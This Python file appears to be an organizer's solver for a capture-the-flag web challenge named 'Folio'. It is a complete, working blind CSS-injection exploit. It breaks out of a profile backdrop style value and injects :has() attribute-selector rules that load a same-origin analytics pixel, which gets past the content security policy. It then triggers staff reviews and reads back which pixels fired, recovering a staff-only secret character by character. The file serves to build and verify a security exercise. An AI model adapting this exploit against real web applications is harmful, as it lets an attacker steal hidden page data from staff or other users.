#!/usr/bin/env python3

import argparse
import html
import random
import re
import string
import sys
import time
from urllib.parse import quote

import requests

# Every printable ASCII character the backdrop field accepts. The field rejects
# only '<'/'>', so those are the sole exclusions; anything else could legitimately
# appear in a review signature and must be probed in discovery.
DISCOVERY_CHARSET = "".join(
    ch
    for ch in string.ascii_letters + string.digits + string.punctuation + " "
    if ch not in "<>"
)


def css_string(value: str) -> str:
    return (
        value.replace("\\", "\\\\")
        .replace('"', '\\"')
        .replace("\n", "\\a ")
        .replace("\r", "\\d ")
    )


def extract_pixel_key(page: str) -> str:
    page = html.unescape(page)
    match = re.search(r"/media/pixel/([^/\s]+)/<tag>\.gif", page)
    if not match:
        raise RuntimeError("Could not find the account's analytics pixel key")
    return match.group(1)


def extract_event_markers(page: str) -> set[str]:
    # The real UI exposes the tag as ordinary server-rendered activity metadata.
    return {
        html.unescape(marker).strip()
        for marker in re.findall(r'data-event-marker="([^"]*)"', page)
    }


def register(session: requests.Session, base: str, username: str, password: str) -> str:
    response = session.post(
        f"{base}/register",
        data={"username": username, "password": password},
        timeout=10,
        allow_redirects=True,
    )
    response.raise_for_status()

    if "Username already exists" in response.text:
        raise RuntimeError("Generated username already exists; rerun the solver")

    response = session.get(f"{base}/insights", timeout=10)
    response.raise_for_status()
    return extract_pixel_key(response.text)


def wrap_backdrop(css: str) -> str:
    # The Appearance page intends this value to be a single CSS background value.
    # Folio interpolates it unsafely into:
    #   .profile-hero{--folio-backdrop:VALUE;}
    # Close that declaration/rule, inject our rules, then reopen it so the generated
    # stylesheet stays syntactically valid.
    return f"#eef2ef;}}{css}.profile-hero{{--folio-backdrop:#eef2ef"


def save_css(session: requests.Session, base: str, css: str) -> None:
    backdrop = wrap_backdrop(css)
    response = session.post(
        f"{base}/settings/appearance",
        data={
            "accent_color": "#2c5144",
            "corner_style": "soft",
            "backdrop": backdrop,
        },
        timeout=10,
        allow_redirects=True,
    )
    response.raise_for_status()

    if "Profile backdrop is limited" in response.text:
        raise RuntimeError(
            "Generated injection exceeded the application's backdrop limit"
        )
    if "Backdrop values cannot contain HTML markup" in response.text:
        raise RuntimeError("Generated injection unexpectedly contained angle brackets")


def trigger_review(session: requests.Session, base: str, username: str) -> None:
    for _ in range(60):
        response = session.post(
            f"{base}/profile/{quote(username, safe='')}/report",
            timeout=10,
            allow_redirects=True,
        )
        response.raise_for_status()

        if "review queue is busy" in response.text.lower():
            time.sleep(0.75)
            continue
        if "reported recently" not in response.text:
            return
        time.sleep(0.5)

    raise RuntimeError("Profile report endpoint remained rate-limited")


def get_markers(session: requests.Session, base: str) -> set[str]:
    response = session.get(f"{base}/insights", timeout=10)
    response.raise_for_status()
    return extract_event_markers(response.text)


def wait_for_markers(
    session: requests.Session, base: str, marker_prefix: str, timeout: float
) -> set[str]:
    """Collect every event marker sharing marker_prefix seen within timeout.

    A single staff render can paint several matching rules at once (one per
    present character, one per candidate), so return all of them rather than the
    first.
    """
    deadline = time.monotonic() + timeout
    seen: set[str] = set()

    def collect():
        for marker in get_markers(session, base):
            if marker.startswith(marker_prefix):
                seen.add(marker)

    while time.monotonic() < deadline:
        collect()
        if seen:
            # Allow a short grace window for the remaining pixels of this render
            # to arrive, then stop early instead of waiting out the full timeout.
            grace = time.monotonic() + 1.5
            while time.monotonic() < grace:
                collect()
                time.sleep(0.3)
            return seen
        time.sleep(0.35)
    return seen


# Distinct painted boxes for the oracle callbacks. Several conditions can be true
# in a single staff render (every present character, during discovery), and each
# matching rule must fetch its own pixel. All rules painting the same box collide
# on the last one in source order, so every rule in a report is given a different
# (element, pseudo) box. These elements are present in every staff profile render
# regardless of the profile's own content.
BOX_POOL = [
    f"{sel}{pseudo}"
    for sel in (
        ".public-profile-wrap",
        ".profile-card",
        ".profile-hero",
        ".profile-avatar",
        ".profile-intro",
        ".profile-handle",
        "h1",
        ".profile-section",
        ".split-heading",
        ".eyebrow",
        "h2",
        ".review-context",
        ".profile-actions",
        "summary",
        "label",
        "select",
        "button",
    )
    for pseudo in (":before", ":after")
]


def probe_rule(condition: str, box: str, callback: str) -> str:
    # A rendered box fetches its content image, so the callback fires only when
    # `condition` holds in the staff DOM. CSP restricts the fetch to this origin,
    # which is why the callback is the same-origin campaign pixel.
    return f"body:has({condition}) {box}{{content:url({callback})}}"


def build_batches(items, run_id, phase, pixel_key, max_css):
    """Pack probe items into reports that fit both the byte budget and the box pool.

    Each item is (meta, marker_suffix, condition_selector). Within a batch every
    rule is assigned a distinct box so simultaneous matches each fetch their own
    pixel. Returns (css, marker_to_meta, batch_prefix) tuples; a batch's markers
    share batch_prefix so stale events and other batches never match it.
    """
    batches = []
    batch_index = 0
    i = 0
    items = list(items)
    while i < len(items):
        rules = []
        marker_to_meta = {}
        batch_prefix = f"{run_id}{phase}{batch_index:x}"
        while i < len(items) and len(rules) < len(BOX_POOL):
            meta, marker_suffix, condition = items[i]
            marker = f"{batch_prefix}{marker_suffix}"
            callback = f"/media/pixel/{pixel_key}/{marker}.gif"
            rule = probe_rule(condition, BOX_POOL[len(rules)], callback)
            tentative = "\n".join(rules + [rule])
            if rules and len(wrap_backdrop(tentative)) > max_css:
                break
            if not rules and len(wrap_backdrop(rule)) > max_css:
                raise RuntimeError(
                    "A single probe rule exceeds --max-css; the known prefix is too "
                    "long for this backdrop budget."
                )
            rules.append(rule)
            marker_to_meta[marker] = meta
            i += 1
        batches.append(("\n".join(rules), marker_to_meta, batch_prefix))
        batch_index += 1
    return batches


def run_batches(
    session, base, username, batches, timeout, review_attempts, label, collect_all=False
):
    """Submit each batch, trigger a staff render, and gather every matched marker.

    Returns the set of meta values whose markers fired across all batches. With
    collect_all, every attempt is run and its markers unioned; otherwise the batch
    stops at the first render that fires anything.
    """
    found = set()
    for batch_no, (css, marker_to_meta, batch_prefix) in enumerate(batches, start=1):
        save_css(session, base, css)
        suffix = f" (batch {batch_no}/{len(batches)})" if len(batches) > 1 else ""
        fired = set()
        for attempt in range(1, review_attempts + 1):
            print(f"[*] {label}{suffix}: review visit {attempt}/{review_attempts}")
            trigger_review(session, base, username)
            fired |= wait_for_markers(session, base, batch_prefix, timeout)
            # A position match is unique, so one hit ends the batch; discovery can
            # paint several boxes per render and a slow pixel may miss a render's
            # grace window, so it reprobes across every attempt instead.
            if fired and not collect_all:
                break
            if not fired:
                print(f"[!] No callback after {timeout:.0f}s; retrying")
        for marker in fired:
            meta = marker_to_meta.get(marker)
            if meta is not None:
                found.add(meta)
    return found


def verify_oracle(session, base, username, pixel_key, run_id, timeout, attempts):
    marker = f"{run_id}ready"
    css = probe_rule(
        "[data-verification]",
        BOX_POOL[0],
        f"/media/pixel/{pixel_key}/{marker}.gif",
    )
    save_css(session, base, css)

    for attempt in range(1, attempts + 1):
        print(f"[*] Oracle self-test: review visit {attempt}/{attempts}")
        trigger_review(session, base, username)
        if wait_for_markers(session, base, marker, timeout):
            print("[+] Staff review CSS oracle is working")
            return
        print(f"[!] No review callback after {timeout:.0f}s; retrying")

    raise RuntimeError(
        "The basic [data-verification] probe never generated an impression. "
        "Check the service logs (`docker compose logs chall`) for 'Review worker' errors."
    )


def discover_charset(session, base, username, pixel_key, run_id, charset, args):
    """Phase 1: find which characters appear anywhere in the staff-only value.

    One `[data-verification*="C"]` substring rule per candidate, batched to fit
    the budget. This collapses the per-position search space from the whole
    printable charset down to just the characters actually present.
    """
    items = [
        (ch, f"{ord(ch):02x}", f'[data-verification*="{css_string(ch)}"]')
        for ch in charset
    ]

    batches = build_batches(items, run_id, "d", pixel_key, args.max_css)
    print(
        f"[*] Phase 1: probing {len(charset)} candidate characters "
        f"in {len(batches)} report(s)"
    )
    present = run_batches(
        session,
        base,
        username,
        batches,
        args.timeout,
        args.review_attempts,
        "Phase 1 charset discovery",
        collect_all=True,
    )
    ordered = "".join(ch for ch in charset if ch in present)
    print(f"[+] Present characters ({len(ordered)}): {ordered!r}")
    if not ordered:
        raise RuntimeError(
            "Charset discovery found no characters. Widen --probe-charset or check "
            "the oracle."
        )
    return ordered


def walk_flag(session, base, username, pixel_key, run_id, candidates, args):
    """Phase 2: per-position prefix brute force over only the present characters."""
    known = args.prefix
    print(f"[+] Phase 2: starting prefix {known!r} over {len(candidates)} characters")

    while True:
        position = len(known)
        items = [
            (ch, f"{ord(ch):02x}", f'[data-verification^="{css_string(known + ch)}"]')
            for ch in candidates
        ]

        batches = build_batches(
            items, run_id, f"p{position:x}", pixel_key, args.max_css
        )
        if len(batches) > 1:
            print(
                f"[*] Position {position}: candidate set needs {len(batches)} batches"
            )
        found = run_batches(
            session,
            base,
            username,
            batches,
            args.timeout,
            args.review_attempts,
            f"Position {position}",
        )

        if not found:
            raise RuntimeError(
                "The oracle works but no candidate matched this position. The next "
                "character is outside the discovered set, or --prefix is wrong."
            )
        if len(found) > 1:
            # A prefix match is unique per position; more than one means stale
            # events leaked in. Keep the longest common extension deterministic.
            print(
                f"[!] Multiple candidates matched position {position}: {sorted(found)}"
            )
        char = sorted(found)[0]
        known += char
        print(f"[+] {known}")

        if char == args.terminator:
            return known


def recover_flag(args) -> str:
    base = args.url.rstrip("/")
    session = requests.Session()
    session.headers["User-Agent"] = "Folio QA/1.0"

    suffix = "".join(
        random.choice(string.ascii_lowercase + string.digits) for _ in range(7)
    )
    username = args.username or f"creator_{suffix}"

    print(f"[+] Registering {username!r}")
    pixel_key = register(session, base, username, args.password)
    print(f"[+] Analytics pixel key: {pixel_key}")

    run_id = "q" + "".join(random.choice("0123456789abcdef") for _ in range(5))

    verify_oracle(
        session, base, username, pixel_key, run_id, args.timeout, args.review_attempts
    )

    candidates = discover_charset(
        session, base, username, pixel_key, run_id, args.probe_charset, args
    )
    if args.terminator not in candidates:
        candidates += args.terminator

    return walk_flag(session, base, username, pixel_key, run_id, candidates, args)


def main():
    parser = argparse.ArgumentParser(
        description="Organizer solver for the Folio blind CSS challenge"
    )
    parser.add_argument("url", nargs="?", default="http://localhost:22019")
    parser.add_argument("--username", help="Use a specific fresh username")
    parser.add_argument("--password", default="solverpass123")
    parser.add_argument("--prefix", default="CYBLTZ2026{", help="Known flag prefix")
    parser.add_argument(
        "--probe-charset",
        default=DISCOVERY_CHARSET,
        help="Characters tried during phase-1 discovery",
    )
    parser.add_argument("--terminator", default="}")
    parser.add_argument("--timeout", type=float, default=25.0)
    parser.add_argument("--review-attempts", type=int, default=2)
    parser.add_argument("--max-css", type=int, default=4500)
    args = parser.parse_args()

    try:
        flag = recover_flag(args)
    except (requests.RequestException, RuntimeError) as exc:
        print(f"[-] {exc}", file=sys.stderr)
        raise SystemExit(1)

    print(f"\n[+] FLAG: {flag}")


if __name__ == "__main__":
    main()
